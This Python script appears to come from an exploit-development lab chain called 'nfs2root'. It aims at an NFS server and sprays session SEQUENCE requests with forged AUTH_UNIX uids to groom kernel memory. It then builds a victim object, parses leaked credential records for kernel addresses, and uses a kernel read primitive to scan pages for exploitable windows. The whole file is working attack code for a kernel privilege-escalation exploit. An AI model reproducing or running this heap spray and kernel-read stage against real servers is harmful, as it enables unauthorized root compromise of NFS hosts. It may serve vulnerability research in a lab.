#!/usr/bin/env python3
"""spray M uids, then victim on the LAST 42 sprayed uids; census density."""
import os,sys,struct,time
HOST="10.0.3.50"; PORT=2049
os.environ["TF_KC"]="1"; os.environ.setdefault("TF_QUIET","1")
sys.argv=[sys.argv[0],HOST,str(PORT),"endgame"]
sys.path.insert(0,"/home/lab/nfs2root/experiments")
import tf2_endgame2 as T, zf_exploit3 as Z, chain2 as C2
K=T.KCX
M=int(os.environ.get("SN","2048")); BASE=int(os.environ.get("SB","200000"))
ch=T._new_chain(); ch.fill96(why="run3")
# --- spray -------------------------------------------------------------
ssid,ca,re=ch.new_slot_session(100,42,"spray")
seq={i:1 for i in range(42)}; ok=0; t0=time.time()
for j in range(M):
    i=j%42
    st=ch.cn.sequence(ssid,seq[i],0,i,cred=Z.cred_unix(BASE+j,0,()),label="spray")[0]
    if st==Z.E_OK: ok+=1; seq[i]+=1
print("spray M=%d ok=%d dt=%.2f"%(M,ok,time.time()-t0),flush=True)
UB=BASE+M-42
_orig=Z.make_ident
def mk(index, tag=None, nslots=Z.SLOTS_PER_PAGE, ngids=Z.NGIDS):
    return Z.Ident(tag if tag is not None else "v%02d"%index,
                   Z.GID_BASE0+Z.GID_STRIDE*index, nslots=nslots, ngids=ngids,
                   uid_base=UB)
Z.make_ident=mk
sid=T.build_victim(ch,None,index=92)
offmap,blob,info=T.wire_map(ch,sid); ch.map_offsets(sid,offmap)
ot=info["anchor_off"]
print("victim uid_base=%d map=%d anchor=%#x records=%s"%(UB,len(offmap),ot,info.get("records")),flush=True)
wire={}
for idx,oj in sorted(offmap.items(),key=lambda kv:kv[1]):
    if oj<=ot: continue
    r=T.parse_rec(blob or b"",ot,oj)
    if r and r["gi"] and r["flavor"]==1: wire[idx]=(r["gi"],r["uid"])
print("wire creds",len(wire),"aligned64",sum(g%64==0 for g,u in wire.values()),flush=True)
def pagerun(pg):
    raw=K.read(pg,0x1000); good=[]
    for o in range(0,0x1000,8):
        u,n=struct.unpack_from("<iI",raw,o); good.append(1<=u<=30 and n==0)
    best=0;span=None;run=0;stt=None
    for j,v in enumerate(good):
        if v:
            run+=1
            if run==1: stt=j*8
            if run>best: best=run;span=(stt,j*8+8)
        else: run=0
    return sum(good),best,span
pgs={}
for g,u in wire.values(): pgs.setdefault(g&~0xFFF,[]).append((g,u))
print("pages",len(pgs),flush=True)
cands=[]
for pg,lst in sorted(pgs.items(),key=lambda kv:-len(kv[1])):
    n,best,span=pagerun(pg)
    print("page %#x leaked=%d gi_like=%d best_run=%d span=%s"%(pg,len(lst),n,best,span),flush=True)
    for g,u in sorted(lst):
        off=g&0xFFF
        if off<=0xF00:
            vals=[struct.unpack_from("<iI",K.read(g+8*i,8)) for i in range(16)]
            if all(1<=x[0]<=30 and x[1]==0 for x in vals): cands.append((g,u,pg))
print("candidate windows:",[(hex(g),u,hex(p)) for g,u,p in cands[:6]],flush=True)
T.rec("run3",sid=sid.hex(),ub=UB,M=M,wire=len(wire),
      pages={hex(p):len(v) for p,v in pgs.items()},cand=[hex(g) for g,u,p in cands])
